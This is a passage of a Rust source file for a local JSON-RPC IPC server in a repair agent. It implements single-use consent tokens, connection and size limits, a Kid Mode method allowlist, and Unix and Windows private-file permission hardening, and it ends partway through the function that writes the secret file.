//! JSON-RPC 2.0 IPC server over Unix domain sockets.
//!
//! Provides a newline-delimited JSON-RPC interface for the Tauri UI and
//! other local consumers to communicate with the running agent.

use crate::agent::{diagnostics, health};
use crate::fix::ai_fix;
use crate::scanner::engine::ScanEngine;
use secrecy::{ExposeSecret, SecretString};
use serde::{Deserialize, Serialize};
use std::path::PathBuf;
use std::time::Instant;
use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};
#[cfg(unix)]
use tokio::net::UnixListener;
use tokio::sync::watch;
use tracing::{debug, error, info, warn};

/// Server start time, set once on first call to `run()`.
static START_TIME: std::sync::OnceLock<Instant> = std::sync::OnceLock::new();

/// IPC shared secret for authenticating local clients.
/// Wrapped in `SecretString` to prevent accidental logging and
/// ensure memory is zeroized on drop.
static IPC_SECRET: std::sync::OnceLock<SecretString> = std::sync::OnceLock::new();

/// Pending consent token with issuance timestamp and optional bound plan digest (#193).
#[derive(Debug, Clone)]
struct StoredConsentToken {
  token: String,
  issued_at: Instant,
  plan_digest: Option<String>,
}

/// Lifetime of any pending single-use consent token (10 minutes).
const CONSENT_TOKEN_TTL: std::time::Duration = std::time::Duration::from_secs(600);

/// Maximum number of concurrent pending consent tokens in memory.
const MAX_CONSENT_TOKENS: usize = 256;

/// Maximum number of pending proposed fix plans in memory.
const MAX_PENDING_FIX_PLANS: usize = 128;

/// Maximum single JSON-RPC request line size (1 MiB) — prevents pre-auth OOM DoS (#193).
const MAX_IPC_LINE_BYTES: usize = 1024 * 1024;

/// Maximum concurrent IPC connections accepted by the agent (#193).
const MAX_CONCURRENT_IPC_CONNECTIONS: usize = 32;

/// First-message read timeout on a newly connected (unauthenticated) IPC socket (#193).
const IPC_INITIAL_READ_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(10);

/// Idle read timeout on an authenticated persistent IPC connection (#193).
const IPC_IDLE_READ_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(300);

/// Drop a connection after this many consecutive failed authentication/parse attempts (#193).
const MAX_CONSECUTIVE_AUTH_FAILURES: u32 = 3;

/// Global concurrency gate for IPC client connections (#193).
static IPC_CONN_SEMAPHORE: std::sync::LazyLock<std::sync::Arc<tokio::sync::Semaphore>> =
  std::sync::LazyLock::new(|| {
    std::sync::Arc::new(tokio::sync::Semaphore::new(MAX_CONCURRENT_IPC_CONNECTIONS))
  });

/// Pending consent tokens, strictly namespaced per consent kind (`__propose_consent__::`,
/// `__discover_consent__::`, `__minecraft_consent__`, `__rollback_consent__::`).
/// Tokens are single-use, bounded in count, and expire after [`CONSENT_TOKEN_TTL`].
static AI_CONSENT_TOKENS: std::sync::LazyLock<
  std::sync::Mutex<std::collections::HashMap<String, StoredConsentToken>>,
> = std::sync::LazyLock::new(|| std::sync::Mutex::new(std::collections::HashMap::new()));

/// Key prefix for `propose_fix` -> `approve_and_execute_fix` consent tokens (#193).
const PROPOSE_CONSENT_KEY_PREFIX: &str = "__propose_consent__";

/// Key prefix for `request_discover_consent` -> `discover_and_fix` consent tokens (#193).
const DISCOVER_CONSENT_KEY_PREFIX: &str = "__discover_consent__";

/// Fixed store key for the Minecraft consent token.
///
/// The Minecraft fix path uses a single pending-token slot (one active fix
/// at a time). Using a stable key avoids a problem-id round-trip while still
/// guaranteeing the expected token comes from server state, never from the
/// caller.
const MINECRAFT_CONSENT_KEY: &str = "__minecraft_consent__";

/// Ceiling on the pre-flight instance copy taken before a Minecraft fix.
///
/// A vanilla instance is well under a gigabyte; a heavily modded one with many
/// worlds can be far larger. Past this, copying costs more time and disk than
/// the fix is worth, and `backup_tree` returns an error rather than covering
/// part of the instance — so the fix is refused with an explanation instead of
/// running on a rollback net that only looks complete.
const MINECRAFT_BACKUP_MAX_BYTES: u64 = 8 * 1024 * 1024 * 1024;

/// Key prefix for rollback consent tokens (pick-list #7).
///
/// Rollback consent is bound to the exact restore target: the store key
/// embeds the snapshot name plus a digest of the (sorted) changed-path set,
/// so a token minted for one snapshot/path-set can never authorize a
/// different restore target — a mismatched target is simply a key miss.
const ROLLBACK_CONSENT_KEY_PREFIX: &str = "__rollback_consent__";

/// Reserved prefix for internally-namespaced consent-store keys.
///
/// Caller-supplied `problem_id` values must never begin with `__`.
const RESERVED_CONSENT_KEY_PREFIX: &str = "__";

fn propose_consent_key(problem_id: &str) -> String {
  format!("{PROPOSE_CONSENT_KEY_PREFIX}::{problem_id}")
}

fn discover_consent_key(problem_id: &str) -> String {
  format!("{DISCOVER_CONSENT_KEY_PREFIX}::{problem_id}")
}

/// Insert a single-use consent token into [`AI_CONSENT_TOKENS`], evicting expired
/// entries and enforcing [`MAX_CONSENT_TOKENS`] (#193).
fn store_consent_token(
  key: String,
  token: String,
  plan_digest: Option<String>,
) -> Result<(), &'static str> {
  let mut map = AI_CONSENT_TOKENS
    .lock()
    .map_err(|_| "consent token store unavailable")?;
  let now = Instant::now();
  map.retain(|_, v| now.saturating_duration_since(v.issued_at) <= CONSENT_TOKEN_TTL);
  if !map.contains_key(&key)
    && map.len() >= MAX_CONSENT_TOKENS
    && let Some(oldest_key) = map
      .iter()
      .min_by_key(|(_, v)| v.issued_at)
      .map(|(k, _)| k.clone())
  {
    map.remove(&oldest_key);
  }
  map.insert(
    key,
    StoredConsentToken {
      token,
      issued_at: now,
      plan_digest,
    },
  );
  Ok(())
}

/// Look up, consume (single-use), check TTL, and constant-time compare a consent token (#193).
/// Returns the optional bound plan digest on success.
fn consume_consent_token(key: &str, provided: &str) -> Result<Option<String>, &'static str> {
  use subtle::ConstantTimeEq;

  let mut map = AI_CONSENT_TOKENS
    .lock()
    .map_err(|_| "consent token store unavailable")?;
  let now = Instant::now();
  map.retain(|_, v| now.saturating_duration_since(v.issued_at) <= CONSENT_TOKEN_TTL);

  let Some(entry) = map.remove(key) else {
    return Err("invalid or expired consent token");
  };
  if now.saturating_duration_since(entry.issued_at) > CONSENT_TOKEN_TTL {
    return Err("invalid or expired consent token");
  }
  let ok: bool = entry.token.as_bytes().ct_eq(provided.as_bytes()).into();
  if !ok {
    return Err("invalid or expired consent token");
  }
  Ok(entry.plan_digest)
}

/// Compute the consent-store key binding a rollback consent token to its
/// exact target (snapshot name + path set). Paths are sorted so ordering
/// differences between mint and use don't break the binding.
fn rollback_consent_key(snapshot_name: &str, changed_paths: &[String]) -> String {
  use sha2::{Digest, Sha256};
  let mut sorted: Vec<&str> = changed_paths.iter().map(String::as_str).collect();
  sorted.sort_unstable();
  let mut hasher = Sha256::new();
  for p in sorted {
    hasher.update(p.as_bytes());
    hasher.update([0u8]);
  }
  format!(
    "{ROLLBACK_CONSENT_KEY_PREFIX}::{snapshot_name}::{:x}",
    hasher.finalize()
  )
}

/// Generate a cryptographically random consent token: hex-encoded 32-byte
/// OS-CSPRNG output (64 hex chars), on all platforms.
fn generate_consent_token() -> String {
  use rand::RngCore;
  let mut buf = [0u8; 32];
  rand::rngs::OsRng.fill_bytes(&mut buf);
  buf.iter().map(|b| format!("{b:02x}")).collect()
}

// ---------------------------------------------------------------------------
// JSON-RPC types
// ---------------------------------------------------------------------------

#[derive(Debug, Deserialize)]
struct JsonRpcRequest {
  jsonrpc: String,
  method: String,
  #[serde(default)]
  params: Option<serde_json::Value>,
  id: serde_json::Value,
}

#[derive(Debug, Serialize)]
pub struct JsonRpcResponse {
  jsonrpc: &'static str,
  #[serde(skip_serializing_if = "Option::is_none")]
  result: Option<serde_json::Value>,
  #[serde(skip_serializing_if = "Option::is_none")]
  error: Option<JsonRpcError>,
  id: serde_json::Value,
}

#[derive(Debug, Serialize)]
struct JsonRpcError {
  code: i32,
  message: String,
}

impl JsonRpcResponse {
  fn success(id: serde_json::Value, result: serde_json::Value) -> Self {
    Self {
      jsonrpc: "2.0",
      result: Some(result),
      error: None,
      id,
    }
  }

  fn error(id: serde_json::Value, code: i32, message: impl Into<String>) -> Self {
    Self {
      jsonrpc: "2.0",
      result: None,
      error: Some(JsonRpcError {
        code,
        message: message.into(),
      }),
      id,
    }
  }

  /// The success `result` payload, if this response is a success.
  /// Exposed for tests that assert on the IPC response shape.
  pub fn result_value(&self) -> Option<&serde_json::Value> {
    self.result.as_ref()
  }

  /// Whether this response carries a JSON-RPC error.
  pub fn is_error(&self) -> bool {
    self.error.is_some()
  }

  /// The JSON-RPC error code, if this response is an error.
  pub fn error_code(&self) -> Option<i32> {
    self.error.as_ref().map(|e| e.code)
  }
}

// ---------------------------------------------------------------------------
// Standard JSON-RPC error codes
// ---------------------------------------------------------------------------

const METHOD_NOT_FOUND: i32 = -32601;
const INVALID_PARAMS: i32 = -32602;
const PARSE_ERROR: i32 = -32700;
const INVALID_REQUEST: i32 = -32600;
const UNAUTHORIZED: i32 = -32001;
const KID_MODE_RESTRICTED: i32 = -32011;

/// Optional runtime latch enabling Kid Mode restriction in addition to
/// `JUSTFIXIT_KID_MODE=1`. Never exposes a remote un-latch path.
static RUNTIME_KID_MODE: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

/// Return `true` when Kid Mode is active via `JUSTFIXIT_KID_MODE` env var or runtime latch.
pub fn is_kid_mode_active() -> bool {
  if RUNTIME_KID_MODE.load(std::sync::atomic::Ordering::Acquire) {
    return true;
  }
  crate::logging::otel::is_local_only_flag_truthy(
    std::env::var("JUSTFIXIT_KID_MODE").ok().as_deref(),
  )
}

/// Latch Kid Mode restriction on for the lifetime of the agent process.
#[allow(dead_code)]
pub fn enable_kid_mode_runtime() {
  RUNTIME_KID_MODE.store(true, std::sync::atomic::Ordering::Release);
}

/// JSON-RPC methods permitted while Kid Mode (`JUSTFIXIT_KID_MODE=1`) is active.
///
/// Strictly limited to `health`, `minecraft_*` diagnostics/repair, and
/// `request_minecraft_consent` (the server-side CSPRNG token minter strictly
/// scoped to `minecraft_apply_fix`).
fn is_method_allowed_in_kid_mode(method: &str) -> bool {
  method == "health" || method.starts_with("minecraft_") || method == "request_minecraft_consent"
}

/// Generate a 32-byte hex-encoded shared secret for IPC authentication.
fn generate_ipc_secret() -> String {
  generate_consent_token() // reuses the same CSPRNG-based hex generator
}

#[cfg(unix)]
#[allow(unsafe_code)]
pub(crate) fn current_euid() -> u32 {
  // SAFETY: `geteuid` is a thread-safe POSIX syscall with no preconditions.
  unsafe { libc::geteuid() }
}

/// Ensure a private directory exists with `0o700` permissions on Unix, owned by
/// the current effective UID, and not a symlink (#193).
pub fn ensure_private_dir(dir: &std::path::Path) -> std::io::Result<()> {
  #[cfg(unix)]
  {
    use std::os::unix::fs::{DirBuilderExt, MetadataExt, PermissionsExt};
    if std::fs::symlink_metadata(dir).is_err() {
      std::fs::DirBuilder::new()
        .recursive(true)
        .mode(0o700)
        .create(dir)?;
    }
    let meta = std::fs::symlink_metadata(dir)?;
    if meta.file_type().is_symlink() || !meta.is_dir() {
      return Err(std::io::Error::new(
        std::io::ErrorKind::InvalidInput,
        "refusing to use symlink or non-directory for private state",
      ));
    }
    if meta.uid() != current_euid() {
      return Err(std::io::Error::new(
        std::io::ErrorKind::PermissionDenied,
        "refusing to use private directory owned by another user",
      ));
    }
    std::fs::set_permissions(dir, std::fs::Permissions::from_mode(0o700))?;
    Ok(())
  }
  #[cfg(windows)]
  {
    ensure_windows_private_dir(dir, false)
  }
  #[cfg(not(any(unix, windows)))]
  {
    std::fs::create_dir_all(dir)
  }
}

/// Like [`ensure_private_dir`], but on Windows also grants Full Access to
/// `BUILTIN\Administrators` (`BA`) alongside the current user SID and
/// `LocalSystem` (`SY`) so Over-the-Shoulder UAC elevation (running as a
/// separate administrator account) can read staged signed packages and write
/// result files while keeping all other standard users locked out.
pub(crate) fn ensure_private_dir_for_elevation(dir: &std::path::Path) -> std::io::Result<()> {
  #[cfg(windows)]
  {
    ensure_windows_private_dir(dir, true)
  }
  #[cfg(not(windows))]
  {
    ensure_private_dir(dir)
  }
}

/// Verify on an open `HANDLE` that a private Windows path is owned by the current
/// process user, `LocalSystem` (`S-1-5-18`), or `BUILTIN\Administrators`
/// (`S-1-5-32-544`), returning the expected current user SID string.
#[cfg(windows)]
#[allow(unsafe_code)]
fn verify_windows_handle_owner_for_expected(
  handle: windows::Win32::Foundation::HANDLE,
  expected_sid_override: Option<&str>,
) -> std::io::Result<String> {
  use std::ffi::c_void;
  use windows::Win32::Foundation::{ERROR_SUCCESS, HLOCAL, LocalFree};
  use windows::Win32::Security::Authorization::{
    ConvertSidToStringSidW, GetSecurityInfo, SE_FILE_OBJECT,
  };
  use windows::Win32::Security::{OWNER_SECURITY_INFORMATION, PSECURITY_DESCRIPTOR, PSID};

  struct LocalFreeGuard(*mut c_void);
  impl Drop for LocalFreeGuard {
    fn drop(&mut self) {
      if !self.0.is_null() {
        // SAFETY: buffer allocated by Win32 security descriptor / SID API.
        let _ = unsafe { LocalFree(HLOCAL(self.0)) };
      }
    }
  }

  let expected_sid = match expected_sid_override {
    Some(s) => s.to_string(),
    None => current_user_sid_string()?,
  };
  let mut owner_sid = PSID::default();
  let mut owner_sd = PSECURITY_DESCRIPTOR::default();
  // SAFETY: `handle` is an open file/directory handle held by caller.
  let err = unsafe {
    GetSecurityInfo(
      handle,
      SE_FILE_OBJECT,
      OWNER_SECURITY_INFORMATION,
      Some(&mut owner_sid),
      None,
      None,
      None,
      Some(&mut owner_sd),
    )
  };
  let _owner_sd_guard = LocalFreeGuard(owner_sd.0);
  if err != ERROR_SUCCESS {
    return Err(std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      format!("GetSecurityInfo failed (error {})", err.0),
    ));
  }

  let mut owner_wstr = windows::core::PWSTR::null();
  // SAFETY: `owner_sid` points into `owner_sd`, kept alive by `_owner_sd_guard`.
  unsafe { ConvertSidToStringSidW(owner_sid, &mut owner_wstr) }.map_err(|e| {
    std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      format!("ConvertSidToStringSidW failed: {e}"),
    )
  })?;
  let _owner_wstr_guard = LocalFreeGuard(owner_wstr.0.cast::<c_void>());
  let owner_str = unsafe { owner_wstr.to_string() }.map_err(|e| {
    std::io::Error::new(
      std::io::ErrorKind::InvalidData,
      format!("invalid UTF-16 owner SID: {e}"),
    )
  })?;
  // Allow current user SID, LocalSystem (`S-1-5-18`), and BUILTIN\Administrators
  // (`S-1-5-32-544`, default `TokenOwner` for elevated Administrator processes).
  // Standard non-admin users can never own objects as Administrators or SYSTEM.
  if owner_str != expected_sid && owner_str != "S-1-5-18" && owner_str != "S-1-5-32-544" {
    return Err(std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      "refusing to use private Windows path owned by another user",
    ));
  }
  Ok(expected_sid)
}

#[cfg(windows)]
#[allow(unsafe_code)]
fn verify_windows_handle_owner(
  handle: windows::Win32::Foundation::HANDLE,
) -> std::io::Result<String> {
  verify_windows_handle_owner_for_expected(handle, None)
}

#[cfg(windows)]
#[allow(unsafe_code)]
/// Verify on an open `HANDLE` that a private Windows path is owned by the
/// current user, `LocalSystem`, or `BUILTIN\Administrators`, has a non-NULL
/// DACL, and grants write/modify ACEs only to those three principals.
pub(crate) fn verify_windows_handle_owner_and_dacl(
  handle: windows::Win32::Foundation::HANDLE,
) -> std::io::Result<String> {
  verify_windows_handle_owner_and_dacl_for_expected(handle, None)
}

#[cfg(windows)]
#[allow(unsafe_code)]
/// Verify on an open `HANDLE` that a private Windows path is owned by
/// `expected_sid_override` (or the current user when `None`), `LocalSystem`
/// (`S-1-5-18`), or `BUILTIN\Administrators` (`S-1-5-32-544`), has a non-NULL
/// DACL, and grants write/modify ACEs only to those principals.
pub(crate) fn verify_windows_handle_owner_and_dacl_for_expected(
  handle: windows::Win32::Foundation::HANDLE,
  expected_sid_override: Option<&str>,
) -> std::io::Result<String> {
  use std::ffi::c_void;
  use windows::Win32::Foundation::{ERROR_SUCCESS, HLOCAL, LocalFree};
  use windows::Win32::Security::Authorization::{
    ConvertSidToStringSidW, GetSecurityInfo, SE_FILE_OBJECT,
  };
  use windows::Win32::Security::{
    ACCESS_ALLOWED_ACE, ACE_HEADER, ACL, ACL_SIZE_INFORMATION, AclSizeInformation,
    DACL_SECURITY_INFORMATION, GetAce, GetAclInformation, PSECURITY_DESCRIPTOR, PSID,
  };

  // GENERIC_ALL | GENERIC_WRITE | FILE_WRITE_DATA | FILE_APPEND_DATA |
  // FILE_WRITE_EA | FILE_DELETE_CHILD | FILE_WRITE_ATTRIBUTES | DELETE |
  // WRITE_DAC | WRITE_OWNER
  const WRITE_OR_MODIFY_MASK: u32 = 0x500D_0156;
  const ACCESS_ALLOWED_ACE_TYPE_U8: u8 = 0;
  // Deny ACE types can only restrict access, never grant write permissions.
  const ACCESS_DENIED_ACE_TYPE_U8: u8 = 1;
  const ACCESS_DENIED_OBJECT_ACE_TYPE_U8: u8 = 6;
  const ACCESS_DENIED_CALLBACK_ACE_TYPE_U8: u8 = 10;
  const ACCESS_DENIED_CALLBACK_OBJECT_ACE_TYPE_U8: u8 = 12;

  struct LocalFreeGuard(*mut c_void);
  impl Drop for LocalFreeGuard {
    fn drop(&mut self) {
      if !self.0.is_null() {
        // SAFETY: buffer allocated by Win32 security descriptor / SID API.
        let _ = unsafe { LocalFree(HLOCAL(self.0)) };
      }
    }
  }

  let expected_sid = verify_windows_handle_owner_for_expected(handle, expected_sid_override)?;
  let mut dacl_ptr: *mut ACL = std::ptr::null_mut();
  let mut sd = PSECURITY_DESCRIPTOR::default();
  // SAFETY: `handle` is an open file/directory handle held by caller.
  let err = unsafe {
    GetSecurityInfo(
      handle,
      SE_FILE_OBJECT,
      DACL_SECURITY_INFORMATION,
      None,
      None,
      Some(&mut dacl_ptr),
      None,
      Some(&mut sd),
    )
  };
  let _sd_guard = LocalFreeGuard(sd.0);
  if err != ERROR_SUCCESS {
    return Err(std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      format!("GetSecurityInfo(DACL) failed (error {})", err.0),
    ));
  }
  if dacl_ptr.is_null() {
    return Err(std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      "refusing private Windows path with NULL DACL",
    ));
  }

  let mut acl_info = ACL_SIZE_INFORMATION::default();
  let acl_info_len = u32::try_from(std::mem::size_of::<ACL_SIZE_INFORMATION>()).map_err(|_| {
    std::io::Error::new(
      std::io::ErrorKind::InvalidData,
      "ACL_SIZE_INFORMATION overflow",
    )
  })?;
  // SAFETY: `dacl_ptr` points into `sd`, kept alive by `_sd_guard`.
  unsafe {
    GetAclInformation(
      dacl_ptr,
      std::ptr::addr_of_mut!(acl_info).cast::<c_void>(),
      acl_info_len,
      AclSizeInformation,
    )
  }
  .map_err(|e| {
    std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      format!("GetAclInformation failed: {e}"),
    )
  })?;

  for idx in 0..acl_info.AceCount {
    let mut ace_ptr: *mut c_void = std::ptr::null_mut();
    // SAFETY: `idx < acl_info.AceCount` and `dacl_ptr` is alive via `_sd_guard`.
    unsafe { GetAce(dacl_ptr, idx, &mut ace_ptr) }.map_err(|e| {
      std::io::Error::new(
        std::io::ErrorKind::PermissionDenied,
        format!("GetAce({idx}) failed: {e}"),
      )
    })?;
    if ace_ptr.is_null() {
      continue;
    }
    // SAFETY: every Win32 ACE starts with `ACE_HEADER`.
    let header = unsafe { &*(ace_ptr.cast::<ACE_HEADER>()) };
    match header.AceType {
      ACCESS_ALLOWED_ACE_TYPE_U8 => {
        // SAFETY: `AceType == ACCESS_ALLOWED_ACE_TYPE` guarantees layout matches `ACCESS_ALLOWED_ACE`.
        let allow_ace = unsafe { &*(ace_ptr.cast::<ACCESS_ALLOWED_ACE>()) };
        if (allow_ace.Mask & WRITE_OR_MODIFY_MASK) != 0 {
          let ace_sid = PSID(
            std::ptr::addr_of!(allow_ace.SidStart)
              .cast_mut()
              .cast::<c_void>(),
          );
          let mut wstr = windows::core::PWSTR::null();
          // SAFETY: `ace_sid` points into `dacl_ptr` alive via `_sd_guard`.
          unsafe { ConvertSidToStringSidW(ace_sid, &mut wstr) }.map_err(|e| {
            std::io::Error::new(
              std::io::ErrorKind::PermissionDenied,
              format!("ConvertSidToStringSidW failed: {e}"),
            )
          })?;
          let _wstr_guard = LocalFreeGuard(wstr.0.cast::<c_void>());
          let ace_sid_str = unsafe { wstr.to_string() }.map_err(|e| {
            std::io::Error::new(
              std::io::ErrorKind::InvalidData,
              format!("invalid UTF-16 ACE SID: {e}"),
            )
          })?;
          if ace_sid_str != expected_sid
            && ace_sid_str != "S-1-5-18"
            && ace_sid_str != "S-1-5-32-544"
          {
            return Err(std::io::Error::new(
              std::io::ErrorKind::PermissionDenied,
              format!("refusing private Windows path granting write access to SID {ace_sid_str}"),
            ));
          }
        }
      }
      ACCESS_DENIED_ACE_TYPE_U8
      | ACCESS_DENIED_OBJECT_ACE_TYPE_U8
      | ACCESS_DENIED_CALLBACK_ACE_TYPE_U8
      | ACCESS_DENIED_CALLBACK_OBJECT_ACE_TYPE_U8 => {
        // Explicit Deny ACEs cannot widen write permissions.
      }
      other => {
        // Fail closed on object/callback/compound/unknown ACE types rather than
        // silently skipping a non-standard Allow ACE.
        return Err(std::io::Error::new(
          std::io::ErrorKind::PermissionDenied,
          format!("refusing private Windows path with unsupported ACE type {other}"),
        ));
      }
    }
  }

  Ok(expected_sid)
}

/// Harden a Windows private state directory (or file) against NTFS junction
/// hijacking and cross-user reads: rejects reparse points, verifies the owner
/// SID matches the current process user, `LocalSystem` (`S-1-5-18`), or
/// `BUILTIN\Administrators` (`S-1-5-32-544`), and applies a protected NTFS DACL
/// granting Full Access strictly to the current user SID and `LocalSystem`
/// (plus `BUILTIN\Administrators` when `include_admins` is `true`).
#[cfg(windows)]
#[allow(unsafe_code)]
pub(crate) fn apply_windows_owner_only_dacl(
  path: &std::path::Path,
  is_dir: bool,
  include_admins: bool,
) -> std::io::Result<()> {
  use std::ffi::c_void;
  use std::os::windows::fs::{MetadataExt, OpenOptionsExt};
  use std::os::windows::io::AsRawHandle;
  use windows::Win32::Foundation::{BOOL, ERROR_SUCCESS, HANDLE, HLOCAL, LocalFree};
  use windows::Win32::Security::Authorization::{
    ConvertStringSecurityDescriptorToSecurityDescriptorW, SDDL_REVISION_1, SE_FILE_OBJECT,
    SetSecurityInfo,
  };
  use windows::Win32::Security::{
    ACL, DACL_SECURITY_INFORMATION, GetSecurityDescriptorDacl, PROTECTED_DACL_SECURITY_INFORMATION,
    PSECURITY_DESCRIPTOR,
  };
  use windows::core::PCWSTR;

  const FILE_ATTRIBUTE_REPARSE_POINT: u32 = 0x0400;
  // FILE_READ_ATTRIBUTES (0x0080) | READ_CONTROL (0x20000) | WRITE_DAC (0x40000)
  // FILE_READ_ATTRIBUTES is required by `File::metadata()` (`GetFileInformationByHandle`).
  const READ_ATTRS_CONTROL_AND_WRITE_DAC: u32 = 0x0006_0080;
  const FILE_FLAG_OPEN_REPARSE_POINT: u32 = 0x0020_0000;
  const FILE_FLAG_BACKUP_SEMANTICS: u32 = 0x0200_0000;

  struct LocalFreeGuard(*mut c_void);
  impl Drop for LocalFreeGuard {
    fn drop(&mut self) {
      if !self.0.is_null() {
        // SAFETY: buffer allocated by Win32 security descriptor / SID API.
        let _ = unsafe { LocalFree(HLOCAL(self.0)) };
      }
    }
  }

  let meta = std::fs::symlink_metadata(path)?;
  if meta.file_type().is_symlink() || (meta.file_attributes() & FILE_ATTRIBUTE_REPARSE_POINT != 0) {
    return Err(std::io::Error::new(
      std::io::ErrorKind::InvalidInput,
      "refusing to use symlink or NTFS reparse point for private state",
    ));
  }
  if is_dir && !meta.file_type().is_dir() {
    return Err(std::io::Error::new(
      std::io::ErrorKind::InvalidInput,
      "refusing to use non-directory for private state",
    ));
  }
  if !is_dir && !meta.file_type().is_file() {
    return Err(std::io::Error::new(
      std::io::ErrorKind::InvalidInput,
      "refusing to use non-regular file for private state",
    ));
  }

  let mut flags = FILE_FLAG_OPEN_REPARSE_POINT;
  if is_dir {
    flags |= FILE_FLAG_BACKUP_SEMANTICS;
  }
  let handle_file = std::fs::OpenOptions::new()
    .access_mode(READ_ATTRS_CONTROL_AND_WRITE_DAC)
    .custom_flags(flags)
    .open(path)?;
  // Re-verify the opened handle itself is not a reparse point (closes TOCTOU
  // between `symlink_metadata(path)` and `open(path)`).
  let handle_meta = handle_file.metadata()?;
  if handle_meta.file_attributes() & FILE_ATTRIBUTE_REPARSE_POINT != 0 {
    return Err(std::io::Error::new(
      std::io::ErrorKind::InvalidInput,
      "refusing to use NTFS reparse point for private state",
    ));
  }
  let handle = HANDLE(handle_file.as_raw_handle());

  let expected_sid = verify_windows_handle_owner(handle)?;

  let sddl = match (is_dir, include_admins) {
    (true, true) => format!("D:P(A;OICI;FA;;;{expected_sid})(A;OICI;FA;;;BA)(A;OICI;FA;;;SY)\0"),
    (true, false) => format!("D:P(A;OICI;FA;;;{expected_sid})(A;OICI;FA;;;SY)\0"),
    (false, true) => format!("D:P(A;;FA;;;{expected_sid})(A;;FA;;;BA)(A;;FA;;;SY)\0"),
    (false, false) => format!("D:P(A;;FA;;;{expected_sid})(A;;FA;;;SY)\0"),
  };
  let sddl_wide: Vec<u16> = sddl.encode_utf16().collect();
  let mut new_sd = PSECURITY_DESCRIPTOR::default();
  // SAFETY: `sddl_wide` is NUL-terminated UTF-16.
  unsafe {
    ConvertStringSecurityDescriptorToSecurityDescriptorW(
      PCWSTR(sddl_wide.as_ptr()),
      SDDL_REVISION_1,
      &mut new_sd,
      None,
    )
  }
  .map_err(|e| {
    std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      format!("ConvertStringSecurityDescriptorToSecurityDescriptorW failed: {e}"),
    )
  })?;
  let _new_sd_guard = LocalFreeGuard(new_sd.0);

  let mut dacl_present = BOOL(0);
  let mut dacl_defaulted = BOOL(0);
  let mut dacl_ptr: *mut ACL = std::ptr::null_mut();
  // SAFETY: `new_sd` is a valid security descriptor kept alive by `_new_sd_guard`.
  unsafe {
    GetSecurityDescriptorDacl(
      new_sd,
      &mut dacl_present,
      &mut dacl_ptr,
      &mut dacl_defaulted,
    )
  }
  .map_err(|e| {
    std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      format!("GetSecurityDescriptorDacl failed: {e}"),
    )
  })?;
  if !dacl_present.as_bool() || dacl_ptr.is_null() {
    return Err(std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      "constructed Windows security descriptor missing DACL",
    ));
  }

  // SAFETY: `handle` is open and `dacl_ptr` points inside `new_sd`.
  let set_err = unsafe {
    SetSecurityInfo(
      handle,
      SE_FILE_OBJECT,
      DACL_SECURITY_INFORMATION | PROTECTED_DACL_SECURITY_INFORMATION,
      None,
      None,
      Some(dacl_ptr.cast_const()),
      None,
    )
  };
  if set_err != ERROR_SUCCESS {
    return Err(std::io::Error::new(
      std::io::ErrorKind::PermissionDenied,
      format!("SetSecurityInfo failed (error {})", set_err.0),
    ));
  }
  Ok(())
}

#[cfg(windows)]
fn ensure_windows_private_dir(dir: &std::path::Path, include_admins: bool) -> std::io::Result<()> {
  if std::fs::symlink_metadata(dir).is_err() {
    std::fs::create_dir_all(dir)?;
  }
  apply_windows_owner_only_dacl(dir, true, include_admins)
}

/// Open an append-only private file (`0o600` + `O_NOFOLLOW` on Unix), refusing
/// symlinks (#193).
fn open_private_append(path: &std::path::Path) -> std::io::Result<std::fs::File> {
  if let Ok(meta) = std::fs::symlink_metadata(path)
    && meta.file_type().is_symlink()
  {
    return Err(std::io::Error::new(
      std::io::ErrorKind::InvalidInput,
      "refusing to open symlink for private file",
    ));
  }
  let mut opts = std::fs::OpenOptions::new();
  opts.create(true).append(true);
  #[cfg(unix)]
  {
    use std::os::unix::fs::OpenOptionsExt;
    opts.mode(0o600).custom_flags(libc::O_NOFOLLOW);
  }
  opts.open(path)
}

/// Tighten permissions on an existing private file to `0o600` on Unix (#193).
fn tighten_private_file_perms(path: &std::path::Path) {
  #[cfg(unix)]
  {
    use std::os::unix::fs::PermissionsExt;
    if let Ok(meta) = std::fs::symlink_metadata(path)
      && !meta.file_type().is_symlink()
      && meta.file_type().is_file()
    {
      let _ = std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o600));
    }
  }
  #[cfg(not(unix))]
  {
    let _ = path;
  }
}

/// Write the IPC shared secret atomically with `0o600` permissions (no
/// `0644 -> 0600` creation race and no symlink follow) (#193).
fn write_secret_file(
  socket_path: &std::path::Path,
  secret: &str,
) -> Result<(), Box<dyn std::error::Error + Send + Sync>> {
  use std::io::Write;

  let secret_path = ipc_secret_path(socket_path);
  let parent = secret_path.parent().ok_or_else(|| {
    std::io::Error::new(
      std::io::ErrorKind::InvalidInput,
      "IPC secret path has no parent directory",
    )
  })?;
  ensure_private_dir(parent)?;

  if let Ok(meta) = std::fs::symlink_metadata(&secret_path)
    && meta.file_type().is_symlink()
  {
    return Err(
      std::io::Error::new(
        std::io::ErrorKind::InvalidInput,
        "refusing to overwrite symlink at IPC secret path",
      )
      .into(),
    );
  }

  let tmp_name = format!(".agent-secret-{}.tmp", &generate_consent_token()[..16]);
  let tmp_path = parent.join(tmp_name);
  let mut opts = std::fs::OpenOptions::new();
  opts.write(true).create_new(true);
  #[cfg(unix)]
  {
    use std::os::unix::fs::OpenOptionsExt;
    opts.mode(0o600);
  }
  let mut file = opts.open(&tmp_path)?;
  if let Err(e) = file
    .write_all(secret.as_bytes())
    .and_then(|()| file.sync_all())
  {
    drop(file);
    let _ = std::fs::remove_file(&tmp_path);
    return Err(e.into());
  }
  drop(file);
  #[cfg(windows)]
  if let Err(e) = apply_windows_owner_only_dacl(&tmp_path, false, false) {
    let _ = std::fs::remove_file(&tmp_path);
    return Err(e.into());
  }
  if let Err(e) = std::fs::rename(&tmp_path, &secret_path) {
    let _ = std::fs::remove_file(&tmp_path);
    return Err(e.into());
  }
